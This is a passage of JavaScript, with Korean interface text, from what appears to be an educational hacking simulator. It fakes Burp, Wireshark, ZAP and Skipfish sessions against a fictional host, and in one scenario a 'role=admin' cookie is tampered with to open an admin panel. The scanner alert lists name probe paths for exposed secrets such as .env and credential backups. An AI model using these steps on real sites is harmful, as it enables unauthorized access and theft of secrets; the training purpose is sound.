  const key = btn.dataset.ck, row = btn.closest('tr'), input = row.querySelector('.cedit');
  if (input && M.cookieJar[key] !== undefined) {
    const oldVal = M.cookieJar[key]; M.cookieJar[key] = input.value;
    out(`[Cookie 변조] ${key}: ${oldVal} → ${input.value}`, 'g');
    renderBurp();
  }
});

function forwardReq() {
  if (!M || !M.interceptedReq) return;
  const hasAdmin = M.cookieJar.role === 'admin';
  const url = M.interceptedReq.url, method = M.interceptedReq.method;
  addHttpHistory(method, url, hasAdmin ? 200 : 200, hasAdmin ? 'admin panel' : 'user dashboard');
  if (hasAdmin) {
    const adminPage = M.targetWeb['http://ubuntu-arena/admin'] || M.targetWeb['http://' + M.targetIP + '/admin'];
    M.adminAccessed = true; M.interceptedReq = null;
    out(`[Forward] 변조된 요청 전달 중...\n\nHTTP/1.1 200 OK\nSet-Cookie: session=${M.cookieJar.session || 'abc'}; role=admin\nContent-Type: text/html\n\n${adminPage ? adminPage.body : '관리자 패널'}` + edu('\n\n💡 쿠키 변조 성공! role=admin 쿠키로 관리자 패널에 접근했어요.\n   서버가 쿠키의 role 값을 그대로 신뢰한 것이 취약점이에요.\n   🛡️ 방어 방법:\n   • Secure + HttpOnly 쿠키 플래그 설정\n   • 역할 정보는 서버 측 세션에 저장 (쿠키에 넣지 않기)\n   • 쿠키 서명(HMAC) 또는 JWT 검증\n   • HTTPS(TLS) 강제 + HSTS 적용'), 'g');
    if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  } else {
    out(`[Forward] 요청 전달 중...\n\nHTTP/1.1 200 OK\nSet-Cookie: session=${M.cookieJar.session || 'abc'}; role=${M.cookieJar.role || 'user'}\nContent-Type: text/html\n\n<h1>일반 사용자 대시보드</h1>\n<p>권한이 부족합니다.</p>` + edu('\n\n💡 아직 일반 사용자 권한이에요.\n   cookie set role=admin 으로 역할을 변조한 뒤 다시 forward 하세요.'), 'w');
    M.interceptedReq = null;
  }
  renderBurp();
}

function addHttpHistory(method, url, status, info) {
  if (!M) return;
  M.httpHistory.push({ method, url, status, length: Math.floor(Math.random() * 2000) + 200 });
  renderBurp();
  flashDock('openBurp');
}

function addSharkPacket(proto, src, dst, info) {
  if (!M) return;
  const ts = new Date().toTimeString().slice(0, 8);
  const n = (M.sharkPackets || []).length + 1;
  M.sharkPackets.push({ no: n, time: ts, src, dst, proto, info });
  if (!byId('winShark').hidden) renderShark();
  flashDock('openShark');
}

function flashDock(id) {
  const btn = byId(id); if (!btn || btn.hidden) return;
  btn.classList.add('alert');
  setTimeout(() => btn.classList.remove('alert'), 1500);
}

/* ── Wireshark GUI ── */
function renderShark() {
  if (!M) return;
  const filter = byId('sharkFilter').value.trim().toLowerCase();
  const pkts = (M.sharkPackets || []).filter(p => {
    if (!filter) return true;
    const f = filter;
    if (f.includes('http.cookie')) return p.proto === 'HTTP' && p.info.toLowerCase().includes('cookie');
    if (f.includes('http')) return p.proto === 'HTTP';
    if (f.includes('tcp')) return p.proto === 'TCP' || p.proto === 'HTTP' || p.proto === 'FTP' || p.proto === 'SSH';
    if (f.includes('arp')) return p.proto === 'ARP';
    if (f.includes('dns')) return p.proto === 'DNS';
    if (f.includes('ftp')) return p.proto === 'FTP';
    if (f.includes('ssh')) return p.proto === 'SSH';
    return p.proto.toLowerCase().includes(f) || p.info.toLowerCase().includes(f);
  });
  const cls = p => ({ HTTP: 'pkt-http', TCP: 'pkt-tcp', ARP: 'pkt-arp', DNS: 'pkt-dns', FTP: 'pkt-ftp', SSH: 'pkt-ssh' }[p] || '');
  byId('sharkBody').innerHTML = pkts.map(p =>
    `<tr class="${cls(p.proto)}" data-pn="${p.no}"><td>${p.no}</td><td>${esc(p.time)}</td><td>${esc(p.src)}</td><td>${esc(p.dst)}</td><td>${esc(p.proto)}</td><td>${esc(p.info)}</td></tr>`
  ).join('') || '<tr><td colspan="6" style="color:var(--muted)">패킷 없음</td></tr>';
}
byId('sharkApply').addEventListener('click', () => renderShark());
byId('sharkFilter').addEventListener('keydown', e => { if (e.key === 'Enter') renderShark(); });
byId('sharkList').addEventListener('click', e => {
  const tr = e.target.closest('tr[data-pn]'); if (!tr || !M) return;
  byId('sharkBody').querySelectorAll('tr').forEach(r => r.classList.remove('sel'));
  tr.classList.add('sel');
  const pn = +tr.dataset.pn, pkt = (M.sharkPackets || []).find(p => p.no === pn);
  if (pkt) {
    byId('sharkDetail').innerHTML = `<b style="color:var(--shark-accent)">Packet #${pkt.no}</b>\n` +
      `Frame: ${Math.floor(Math.random() * 500) + 60} bytes on wire\n` +
      `Protocol: ${pkt.proto}\n` +
      `${pkt.src} → ${pkt.dst}\n` +
      `Info: ${esc(pkt.info)}`;
  }
});

/* ── OWASP ZAP GUI ── */
byId('zapTabs').addEventListener('click', e => {
  const zt = e.target.dataset.zt; if (!zt) return;
  byId('zapTabs').querySelectorAll('.ztab').forEach(b => b.classList.toggle('on', b.dataset.zt === zt));
  byId('zapScan').hidden = zt !== 'scan'; byId('zapAlerts').hidden = zt !== 'alerts'; byId('zapHistory').hidden = zt !== 'history'; byId('zapSpider').hidden = zt !== 'spider'; byId('zapAscan').hidden = zt !== 'ascan';
});
byId('zapAttack').addEventListener('click', () => { if (!M || M.zapScanning) return; zapScan(); });
byId('zapStop').addEventListener('click', () => { if (!M || !M.zapScanning) return; M.zapScanning = false; byId('zapAttack').disabled = false; byId('zapStop').disabled = true; byId('zapPval').textContent = 'Stopped'; tprint('[ZAP] 스캔 중단됨', 'w'); });

function zapScan() {
  if (!M) return;
  const urlInput = byId('zapUrl').value.trim() || 'http://ubuntu-arena';
  if (urlInput !== 'http://ubuntu-arena' && urlInput !== 'http://' + M.targetIP && urlInput !== 'ubuntu-arena' && urlInput !== M.targetIP) {
    tprint(`[ZAP] ${urlInput}: 대상에 연결할 수 없습니다`, 'e'); return;
  }
  M.zapScanning = true; M.zapDone = false;
  M.zapAlerts = []; M.zapHistory = []; M.zapSites = [];
  byId('zapAttack').disabled = true; byId('zapStop').disabled = false;
  byId('zapFill').style.width = '0%'; byId('zapPval').textContent = 'Spider...';
  tprint(`[ZAP] Spidering http://ubuntu-arena ...`, 'g');

  const baseAlerts = [
    { name: 'X-Frame-Options Header Not Set', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 1021, wasc: 15, desc: 'X-Frame-Options 헤더가 설정되지 않아 클릭재킹(Clickjacking) 공격에 취약합니다.' },
    { name: 'Missing Anti-clickjacking Header', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 1021, wasc: 15, desc: '클릭재킹 방지 헤더가 누락되어 iframe을 통한 UI 조작이 가능합니다.' },
    { name: 'Server Leaks Version via Server HTTP Response Header', risk: 'low', confidence: 'High', url: 'http://ubuntu-arena/', cwe: 200, wasc: 13, desc: 'Server 응답 헤더에서 Apache/2.4.52 버전 정보가 노출되어 있습니다.' },
    { name: 'X-Content-Type-Options Header Missing', risk: 'low', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 693, wasc: 15, desc: 'X-Content-Type-Options: nosniff 헤더가 없어 MIME 스니핑 공격이 가능합니다.' },
    { name: 'Cookie No HttpOnly Flag', risk: 'low', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 1004, wasc: 13, desc: 'Set-Cookie에 HttpOnly 플래그가 없어 JavaScript로 쿠키에 접근할 수 있습니다.' },
    { name: 'Information Disclosure - Debug Error Messages', risk: 'info', confidence: 'Medium', url: 'http://ubuntu-arena/error', cwe: 200, wasc: 13, desc: '디버그 에러 메시지가 노출되어 내부 구조 정보가 유출됩니다.' },
  ];
  const pathAlerts = {
    web_vuln: [
      { name: 'Application Error Disclosure', risk: 'high', confidence: 'Medium', url: 'http://ubuntu-arena/.env', cwe: 200, wasc: 13, desc: '환경 설정 파일(.env)이 외부에 노출되어 DB 비밀번호 등 민감 정보가 유출됩니다.' },
      { name: 'Directory Browsing (Systemic)', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/icons/', cwe: 548, wasc: 48, desc: '디렉터리 인덱싱이 활성화되어 파일 목록이 노출됩니다.' },
    ],
    dir_enum: [
      { name: 'Backup File Disclosure', risk: 'high', confidence: 'Medium', url: 'http://ubuntu-arena/backup/credentials.txt', cwe: 530, wasc: 34, desc: '백업 디렉터리에 자격증명 파일이 노출되어 있습니다.' },
      { name: 'Hidden File Found', risk: 'med', confidence: 'High', url: 'http://ubuntu-arena/.git/config', cwe: 538, wasc: 13, desc: 'Git 설정 파일이 웹 루트에 노출되어 소스 코드 유출이 가능합니다.' },
    ],
    sqli_login: [
      { name: 'SQL Injection', risk: 'high', confidence: 'High', url: 'http://ubuntu-arena/login', cwe: 89, wasc: 19, desc: '로그인 폼의 username 파라미터에 SQL Injection 취약점이 존재합니다.' },
    ],
    sqli_union: [
      { name: 'SQL Injection (UNION)', risk: 'high', confidence: 'High', url: 'http://ubuntu-arena/search?q=', cwe: 89, wasc: 19, desc: '검색 파라미터에 UNION 기반 SQL Injection 취약점이 존재합니다.' },
    ],
    cookie_hijack: [
      { name: 'Cookie without SameSite Attribute', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 1275, wasc: 13, desc: 'SameSite 속성 없이 쿠키가 설정되어 CSRF 공격에 취약합니다.' },
      { name: 'Absence of Anti-CSRF Tokens', risk: 'low', confidence: 'Low', url: 'http://ubuntu-arena/login', cwe: 352, wasc: 9, desc: 'CSRF 토큰이 없어 크로스사이트 요청 위조가 가능합니다.' },
    ],
    web_login_enum: [
      { name: 'Weak Authentication Method', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 287, wasc: 1, desc: '사용자 열거가 가능한 인증 메커니즘이 발견되었습니다.' },
    ],
  };
  const extra = pathAlerts[M.attackPath] || [];
  const allAlerts = [...extra, ...baseAlerts];
  const spiderPages = ['/', '/login', '/about', '/icons/', '/robots.txt', '/sitemap.xml'];
  if (M.attackPath === 'web_vuln') spiderPages.push('/.env', '/config');
  if (M.attackPath === 'dir_enum') spiderPages.push('/backup/', '/backup/credentials.txt', '/.git/');

  let step = 0; const totalSteps = spiderPages.length + allAlerts.length;
  function tick() {
    if (!M || !M.zapScanning) return;
    if (step < spiderPages.length) {
      const pg = spiderPages[step];
      M.zapSites.push(pg);
      M.zapHistory.push({ method: 'GET', url: 'http://ubuntu-arena' + pg, code: pg.includes('error') ? 404 : 200, rtt: Math.floor(Math.random() * 80) + 5, alert: '' });
      addSharkPacket('HTTP', '10.66.0.9', M.targetIP, `GET ${pg} HTTP/1.1`);
      byId('zapPval').textContent = `Spider... ${pg}`;
    } else {
      const ai = step - spiderPages.length;
      if (ai === 0) { byId('zapPval').textContent = 'Active Scan...'; tprint('[ZAP] Active Scan 시작...', 'g'); }
      if (ai < allAlerts.length) {
        M.zapAlerts.push(allAlerts[ai]);
        const a = allAlerts[ai];
        M.zapHistory.push({ method: 'GET', url: a.url, code: 200, rtt: Math.floor(Math.random() * 120) + 10, alert: a.risk });
      }
    }
    step++;
    const pct = Math.min(100, Math.round(step / totalSteps * 100));
    byId('zapFill').style.width = pct + '%';
    renderZap();
    if (step >= totalSteps) {
      M.zapScanning = false; M.zapDone = true;
      byId('zapAttack').disabled = false; byId('zapStop').disabled = true;
      byId('zapPval').textContent = 'Complete';
      tprint(`[ZAP] 스캔 완료 — ${M.zapAlerts.length}개 취약점 발견` + edu('\n\n💡 Alerts 탭에서 발견된 취약점을 확인하세요.\n   High(빨강)가 가장 위험한 취약점이에요.\n   각 항목의 CWE/WASC ID로 상세 정보를 찾을 수 있어요.'), 'g');
      flashDock('openZap');
      return;
    }
    setTimeout(tick, 300 + Math.random() * 400);
  }
  setTimeout(tick, 500);
}

function renderZap() {
  if (!M) return;
  const tree = byId('zapTree');
  if (M.zapSites.length) {
    tree.innerHTML = `<div class="zt-node zt-ctx">▼ Contexts</div><div class="zt-node" style="padding-left:14px">📋 Default Context</div><div class="zt-node zt-ctx" style="margin-top:4px">▼ Sites</div>` +
      M.zapSites.map(s => `<div class="zt-node zt-site" style="padding-left:14px">📄 ${esc(s)}</div>`).join('');
  } else {
    tree.innerHTML = '<span class="zt-empty">스캔 후 사이트 트리가 표시됩니다</span>';
  }
  const counts = { high: 0, med: 0, low: 0, info: 0 };
  (M.zapAlerts || []).forEach(a => counts[a.risk]++);
  byId('zsHigh').textContent = counts.high;
  byId('zsMed').textContent = counts.med;
  byId('zsLow').textContent = counts.low;
  byId('zsInfo').textContent = counts.info;
  const riskLabel = { high: 'High', med: 'Medium', low: 'Low', info: 'Informational' };
  byId('zapAlist').innerHTML = (M.zapAlerts || []).map((a, i) =>
    `<div class="zap-arow" data-ai="${i}"><div class="zap-aflag ${a.risk}"></div><div class="zap-aname">${esc(a.name)}</div><div class="zap-acount">${riskLabel[a.risk]}</div></div>`
  ).join('') || '<div style="padding:12px;color:#999;font-size:12px">스캔을 실행하면 취약점이 여기에 표시됩니다</div>';
  const hbody = byId('zapHBody');
  const alertCls = r => r === 'high' ? 'style="color:#e8553f;font-weight:700"' : r === 'med' ? 'style="color:#f2a033"' : r === 'low' ? 'style="color:#e8d13f"' : '';
  hbody.innerHTML = (M.zapHistory || []).map((h, i) =>
    `<tr><td>${i + 1}</td><td>${esc(h.method)}</td><td>${esc(h.url)}</td><td>${h.code}</td><td>${h.rtt}ms</td><td ${alertCls(h.alert)}>${h.alert ? '⚠' : ''}</td></tr>`
  ).join('') || '<tr><td colspan="6" style="color:#999;text-align:center;padding:12px">기록 없음</td></tr>';
}
byId('zapAlist').addEventListener('click', e => {
  const row = e.target.closest('.zap-arow'); if (!row || !M) return;
  byId('zapAlist').querySelectorAll('.zap-arow').forEach(r => r.classList.remove('sel'));
  row.classList.add('sel');
  const ai = +row.dataset.ai, a = (M.zapAlerts || [])[ai];
  if (a) {
    const riskLabel = { high: 'High', med: 'Medium', low: 'Low', info: 'Informational' };
    const riskColor = { high: '#e8553f', med: '#f2a033', low: '#e8d13f', info: '#4fb3e8' };
    byId('zapAdetail').innerHTML =
      `<b>${esc(a.name)}</b>\n` +
      `URL:         ${esc(a.url)}\n` +
      `Risk:        <span style="color:${riskColor[a.risk]};font-weight:700">${riskLabel[a.risk]}</span>\n` +
      `Confidence:  ${a.confidence}\n` +
      `CWE ID:      ${a.cwe}\n` +
      `WASC ID:     ${a.wasc}\n\n` +
      `<b>Description:</b>\n${esc(a.desc)}`;
  }
});

/* ── ZAP Tools 메뉴 ── */
byId('zapToolsMenu').addEventListener('click', e => { e.stopPropagation(); byId('zapToolsDrop').classList.toggle('open'); });
document.addEventListener('click', () => { const d = document.getElementById('zapToolsDrop'); if (d) d.classList.remove('open'); });
function zapSwitchTab(zt) {
  byId('zapTabs').querySelectorAll('.ztab').forEach(b => b.classList.toggle('on', b.dataset.zt === zt));
  byId('zapScan').hidden = zt !== 'scan'; byId('zapAlerts').hidden = zt !== 'alerts'; byId('zapHistory').hidden = zt !== 'history'; byId('zapSpider').hidden = zt !== 'spider'; byId('zapAscan').hidden = zt !== 'ascan';
}
byId('zapToolsDrop').addEventListener('click', e => {
  const opt = e.target.closest('.zm-opt'); if (!opt || !M) return;
  e.stopPropagation(); byId('zapToolsDrop').classList.remove('open');
  if (opt.dataset.tool === 'spider') { byId('zapSpiderTab').hidden = false; zapSwitchTab('spider'); }
  else if (opt.dataset.tool === 'activescan') { byId('zapAscanTab').hidden = false; zapSwitchTab('ascan'); }
});

/* ── ZAP Spider (Tools → Spider) ── */
function zapValidateUrl(val) {
  const u = val.trim() || 'http://ubuntu-arena';
  if (M && (u === 'http://ubuntu-arena' || u === 'http://' + M.targetIP || u === 'ubuntu-arena' || u === M.targetIP)) return true;
  tprint(`[ZAP] ${u}: 대상에 연결할 수 없습니다`, 'e'); return false;
}
byId('zapSpiderStart').addEventListener('click', () => { if (!M || M.zapSpiderRunning) return; zapSpider(); });
byId('zapSpiderStop').addEventListener('click', () => { if (!M || !M.zapSpiderRunning) return; M.zapSpiderRunning = false; byId('zapSpiderStart').disabled = false; byId('zapSpiderStop').disabled = true; byId('zapSpPval').textContent = 'Stopped'; tprint('[ZAP Spider] 중단됨', 'w'); });
function zapSpider() {
  if (!M || !zapValidateUrl(byId('zapSpiderUrl').value)) return;
  M.zapSpiderRunning = true; M.zapSpiderDone = false;
  M.zapSites = []; M.zapHistory = [];
  byId('zapSpiderStart').disabled = true; byId('zapSpiderStop').disabled = false;
  byId('zapSpFill').style.width = '0%'; byId('zapSpPval').textContent = 'Crawling...';
  byId('zapSpBody').innerHTML = '';
  tprint('[ZAP Spider] Spidering http://ubuntu-arena ...', 'g');
  const pages = ['/', '/login', '/about', '/icons/', '/robots.txt', '/sitemap.xml', '/index.html', '/css/', '/js/'];
  if (M.attackPath === 'web_vuln') pages.push('/.env', '/config', '/error');
  if (M.attackPath === 'dir_enum') pages.push('/backup/', '/backup/credentials.txt', '/.git/', '/.git/config');
  if (M.attackPath === 'sqli_login' || M.attackPath === 'sqli_union') pages.push('/search', '/admin', '/dashboard');
  if (M.attackPath === 'cookie_hijack') pages.push('/profile', '/settings', '/api/session');
  if (M.attackPath === 'web_login_enum') pages.push('/register', '/forgot-password', '/api/users');
  let step = 0;
  function tick() {
    if (!M || !M.zapSpiderRunning) return;
    if (step < pages.length) {
      const pg = pages[step], code = pg.includes('error') ? 404 : 200;
      M.zapSites.push(pg);
      M.zapHistory.push({ method: 'GET', url: 'http://ubuntu-arena' + pg, code, rtt: Math.floor(Math.random() * 80) + 5, alert: '' });
      addSharkPacket('HTTP', '10.66.0.9', M.targetIP, `GET ${pg} HTTP/1.1`);
      byId('zapSpBody').innerHTML += `<tr><td>http://ubuntu-arena${esc(pg)}</td><td>GET</td><td>${code}</td><td>${code === 200 ? 'OK' : 'Not Found'}</td></tr>`;
      byId('zapSpPval').textContent = `Crawling... ${pg}`;
      byId('zapSpFill').style.width = Math.round((step + 1) / pages.length * 100) + '%';
    }
    step++; renderZap();
    if (step >= pages.length) {
      M.zapSpiderRunning = false; M.zapSpiderDone = true;
      byId('zapSpiderStart').disabled = false; byId('zapSpiderStop').disabled = true; byId('zapSpPval').textContent = 'Complete';
      tprint(`[ZAP Spider] 완료 — ${M.zapSites.length}개 URL 발견` + edu('\n\n💡 Spider가 사이트를 크롤링해서 URL을 수집했어요.\n   Sites 트리에서 발견된 페이지를 확인하세요.\n   이제 Tools → Active Scan으로 취약점 스캔을 시작할 수 있어요.'), 'g');
      flashDock('openZap'); return;
    }
    setTimeout(tick, 200 + Math.random() * 300);
  }
  setTimeout(tick, 400);
}

/* ── ZAP Active Scan (Tools → Active Scan) ── */
byId('zapAscanStart').addEventListener('click', () => { if (!M || M.zapAscanRunning) return; zapActiveScan(); });
byId('zapAscanStop').addEventListener('click', () => { if (!M || !M.zapAscanRunning) return; M.zapAscanRunning = false; byId('zapAscanStart').disabled = false; byId('zapAscanStop').disabled = true; byId('zapAsPval').textContent = 'Stopped'; tprint('[ZAP Active Scan] 중단됨', 'w'); });
function zapActiveScan() {
  if (!M || !zapValidateUrl(byId('zapAscanUrl').value)) return;
  if (!M.zapSites || M.zapSites.length === 0) {
    M.zapSites = ['/', '/login', '/about', '/icons/', '/robots.txt'];
    if (M.attackPath === 'web_vuln') M.zapSites.push('/.env', '/config');
    if (M.attackPath === 'dir_enum') M.zapSites.push('/backup/', '/.git/');
    if (M.attackPath === 'sqli_login' || M.attackPath === 'sqli_union') M.zapSites.push('/search', '/admin');
  }
  M.zapAscanRunning = true; M.zapAscanDone = false; M.zapAlerts = [];
  byId('zapAscanStart').disabled = true; byId('zapAscanStop').disabled = false;
  byId('zapAsFill').style.width = '0%'; byId('zapAsPval').textContent = 'Scanning...';
  byId('zapAsBody').innerHTML = '';
  tprint('[ZAP Active Scan] Scanning http://ubuntu-arena ...', 'g');
  const baseAlerts = [
    { name: 'X-Frame-Options Header Not Set', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 1021, wasc: 15, desc: 'X-Frame-Options 헤더가 설정되지 않아 클릭재킹(Clickjacking) 공격에 취약합니다.' },
    { name: 'Missing Anti-clickjacking Header', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 1021, wasc: 15, desc: '클릭재킹 방지 헤더가 누락되어 iframe을 통한 UI 조작이 가능합니다.' },
    { name: 'Server Leaks Version via Server HTTP Response Header', risk: 'low', confidence: 'High', url: 'http://ubuntu-arena/', cwe: 200, wasc: 13, desc: 'Server 응답 헤더에서 Apache/2.4.52 버전 정보가 노출되어 있습니다.' },
    { name: 'X-Content-Type-Options Header Missing', risk: 'low', confidence: 'Medium', url: 'http://ubuntu-arena/', cwe: 693, wasc: 15, desc: 'X-Content-Type-Options: nosniff 헤더가 없어 MIME 스니핑 공격이 가능합니다.' },
    { name: 'Cookie No HttpOnly Flag', risk: 'low', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 1004, wasc: 13, desc: 'Set-Cookie에 HttpOnly 플래그가 없어 JavaScript로 쿠키에 접근할 수 있습니다.' },
    { name: 'Information Disclosure - Debug Error Messages', risk: 'info', confidence: 'Medium', url: 'http://ubuntu-arena/error', cwe: 200, wasc: 13, desc: '디버그 에러 메시지가 노출되어 내부 구조 정보가 유출됩니다.' },
  ];
  const pathAlerts = {
    web_vuln: [{ name: 'Application Error Disclosure', risk: 'high', confidence: 'Medium', url: 'http://ubuntu-arena/.env', cwe: 200, wasc: 13, desc: '환경 설정 파일(.env)이 외부에 노출되어 DB 비밀번호 등 민감 정보가 유출됩니다.' }, { name: 'Directory Browsing (Systemic)', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/icons/', cwe: 548, wasc: 48, desc: '디렉터리 인덱싱이 활성화되어 파일 목록이 노출됩니다.' }],
    dir_enum: [{ name: 'Backup File Disclosure', risk: 'high', confidence: 'Medium', url: 'http://ubuntu-arena/backup/credentials.txt', cwe: 530, wasc: 34, desc: '백업 디렉터리에 자격증명 파일이 노출되어 있습니다.' }, { name: 'Hidden File Found', risk: 'med', confidence: 'High', url: 'http://ubuntu-arena/.git/config', cwe: 538, wasc: 13, desc: 'Git 설정 파일이 웹 루트에 노출되어 소스 코드 유출이 가능합니다.' }],
    sqli_login: [{ name: 'SQL Injection', risk: 'high', confidence: 'High', url: 'http://ubuntu-arena/login', cwe: 89, wasc: 19, desc: '로그인 폼의 username 파라미터에 SQL Injection 취약점이 존재합니다.' }],
    sqli_union: [{ name: 'SQL Injection (UNION)', risk: 'high', confidence: 'High', url: 'http://ubuntu-arena/search?q=', cwe: 89, wasc: 19, desc: '검색 파라미터에 UNION 기반 SQL Injection 취약점이 존재합니다.' }],
    cookie_hijack: [{ name: 'Cookie without SameSite Attribute', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 1275, wasc: 13, desc: 'SameSite 속성 없이 쿠키가 설정되어 CSRF 공격에 취약합니다.' }, { name: 'Absence of Anti-CSRF Tokens', risk: 'low', confidence: 'Low', url: 'http://ubuntu-arena/login', cwe: 352, wasc: 9, desc: 'CSRF 토큰이 없어 크로스사이트 요청 위조가 가능합니다.' }],
    web_login_enum: [{ name: 'Weak Authentication Method', risk: 'med', confidence: 'Medium', url: 'http://ubuntu-arena/login', cwe: 287, wasc: 1, desc: '사용자 열거가 가능한 인증 메커니즘이 발견되었습니다.' }],
  };
  const extra = pathAlerts[M.attackPath] || [];
  const allAlerts = [...extra, ...baseAlerts];
  const attacks = ['SQL Injection', 'Cross Site Scripting (Reflected)', 'Path Traversal', 'Remote File Inclusion', 'Server Side Include', 'Parameter Tampering', 'CRLF Injection', 'External Redirect'];
  const scanUrls = M.zapSites.slice();
  const totalSteps = scanUrls.length + allAlerts.length;
  let step = 0;
  function tick() {
    if (!M || !M.zapAscanRunning) return;
    if (step < scanUrls.length) {
      const url = scanUrls[step], atk = attacks[step % attacks.length];
      byId('zapAsBody').innerHTML += `<tr><td>http://ubuntu-arena${esc(url)}</td><td>${atk}</td><td style="color:var(--ok)">Complete</td><td>-</td></tr>`;
      byId('zapAsPval').textContent = `Scanning http://ubuntu-arena${url}...`;
      M.zapHistory.push({ method: 'GET', url: 'http://ubuntu-arena' + url, code: 200, rtt: Math.floor(Math.random() * 120) + 10, alert: '' });
      addSharkPacket('HTTP', '10.66.0.9', M.targetIP, `GET ${url}?test=${atk.replace(/\s/g, '').substring(0, 6)} HTTP/1.1`);
    } else {
      const ai = step - scanUrls.length;
      if (ai < allAlerts.length) {
        const a = allAlerts[ai];
        M.zapAlerts.push(a);
        M.zapHistory.push({ method: 'GET', url: a.url, code: 200, rtt: Math.floor(Math.random() * 120) + 10, alert: a.risk });
        byId('zapAsBody').innerHTML += `<tr><td>${esc(a.url)}</td><td>-</td><td style="color:#e8553f;font-weight:700">Found</td><td><span class="zap-aflag ${a.risk}" style="display:inline-block;width:8px;height:8px;vertical-align:middle;margin-right:4px"></span>${esc(a.name.length > 35 ? a.name.substring(0, 32) + '...' : a.name)}</td></tr>`;
      }
    }
    step++;
    byId('zapAsFill').style.width = Math.min(100, Math.round(step / totalSteps * 100)) + '%';
    renderZap();
    if (step >= totalSteps) {
      M.zapAscanRunning = false; M.zapAscanDone = true;
      byId('zapAscanStart').disabled = false; byId('zapAscanStop').disabled = true; byId('zapAsPval').textContent = 'Complete';
      tprint(`[ZAP Active Scan] 완료 — ${M.zapAlerts.length}개 취약점 발견` + edu('\n\n💡 Active Scan이 각 URL에 공격 패턴을 보내 취약점을 찾았어요.\n   Alerts 탭에서 발견된 취약점의 상세 정보를 확인하세요.\n   High(빨강)가 가장 위험한 취약점이에요.\n   각 항목의 CWE/WASC ID로 상세 정보를 찾을 수 있어요.'), 'g');
      flashDock('openZap'); return;
    }
    setTimeout(tick, 250 + Math.random() * 350);
  }
  setTimeout(tick, 400);
}

/* ── Skipfish GUI ── */
document.querySelectorAll('.sf-tab').forEach(t => t.addEventListener('click', () => {
  document.querySelectorAll('.sf-tab').forEach(x => x.classList.remove('on'));
  t.classList.add('on');
  const st = t.dataset.st;
  byId('sfScan').hidden = st !== 'scan';
  byId('sfReport').hidden = st !== 'report';
}));
document.querySelectorAll('.sf-stitle').forEach(h => h.addEventListener('click', () => {
  const tid = h.dataset.sfToggle; if (!tid) return;
  const body = byId(tid); body.hidden = !body.hidden;
  h.querySelector('i').textContent = body.hidden ? 'click to expand' : 'click to collapse';
}));
byId('sfStart').addEventListener('click', () => { if (!M || M.sfScanning) return; sfStartScan(); });
byId('sfStop').addEventListener('click', () => {
  if (!M || !M.sfScanning) return;
  M.sfScanning = false; byId('sfStart').disabled = false; byId('sfStop').disabled = true;
  sfTermLine('[!] Scan interrupted by user.', 'sf-amber');
  tprint('[Skipfish] 스캔이 중단되었습니다', 'w');
});

function sfTermLine(text, cls) {
  const term = byId('sfTerminal');
  const d = document.createElement('div');
  d.className = 'sf-line ' + (cls || '');
  d.textContent = text;
  term.appendChild(d);
  term.scrollTop = term.scrollHeight;
}
function sfTermStat(label, val) {
  const term = byId('sfTerminal');
  const d = document.createElement('div');
  d.className = 'sf-line';
  d.innerHTML = `<span class="sf-stat-label">${esc(label)}</span><span class="sf-stat-val">${esc(val)}</span>`;
  term.appendChild(d);
  term.scrollTop = term.scrollHeight;
}

function sfStartScan() {
  if (!M) return;
  const urlVal = byId('sfUrl').value.trim() || 'http://ubuntu-arena';
  let t = urlVal.replace(/^https?:\/\//, '').replace(/\/+$/, '');
  if (t !== 'ubuntu-arena' && t !== M.targetIP) {
    sfTermLine(`[!] Cannot connect to ${t}`, 'sf-red'); return;
  }
  M.sfScanning = true; M.sfDone = false;
  byId('sfStart').disabled = true; byId('sfStop').disabled = false;
  byId('sfUrl').value = urlVal.startsWith('http') ? urlVal : 'http://' + urlVal;

  const term = byId('sfTerminal');
  term.innerHTML = '';
  sfTermLine('skipfish version 2.10b by lcamtu@google.com', 'sf-green');
  sfTermLine('', '');
  sfTermLine(`  - ${M.targetIP} -`, 'sf-cyan');

  const ap = M.attackPath || 'web_recon';
  const basePages = ['/', '/index.html', '/login', '/about', '/icons/', '/robots.txt', '/sitemap.xml'];
  const pathPages = {
    web_vuln: ['/.env', '/debug/', '/admin/config', '/server-status', '/phpinfo.php'],
    dir_enum: ['/backup/', '/backup/db.sql.gz', '/.git/config', '/admin/', '/config.php.bak'],
    sqli_login: ['/login', '/search', '/search?q=test', '/admin/', '/api/users'],
    sqli_union: ['/search', '/search?q=1', '/products', '/api/data', '/export'],
    cookie_hijack: ['/profile', '/settings', '/dashboard', '/api/session', '/logout'],
    web_login_enum: ['/login', '/register', '/forgot-password', '/api/auth', '/admin/login'],
    web_recon: ['/readme.html', '/changelog.txt', '/wp-admin/', '/feed/', '/xmlrpc.php'],
    brute_force: ['/login', '/admin/', '/api/auth', '/portal', '/ssh-keys/'],
  };
  const crawlPages = [...new Set([...basePages, ...(pathPages[ap] || [])])];
  const docTypes = [
    { name: 'text/html', count: Math.floor(crawlPages.length * 1.5) + 10 },
    { name: 'application/javascript', count: 15 + Math.floor(Math.random() * 10) },
    { name: 'text/css', count: 30 + Math.floor(Math.random() * 25) },
    { name: 'image/png', count: 20 + Math.floor(Math.random() * 20) },
    { name: 'image/jpeg', count: 5 + Math.floor(Math.random() * 5) },
    { name: 'image/gif', count: 3 + Math.floor(Math.random() * 5) },
    { name: 'text/plain', count: 60 + Math.floor(Math.random() * 50) },
    { name: 'application/pdf', count: Math.random() > .5 ? 1 : 0 },
    { name: 'text/xml', count: 2 + Math.floor(Math.random() * 3) },
  ].filter(d => d.count > 0);

  const baseIssues = [
    { sev: 'info', name: 'New HTTP cookie added', count: 2 + Math.floor(Math.random() * 3) },
    { sev: 'info', name: "New 'Server' header value seen", count: 1 },
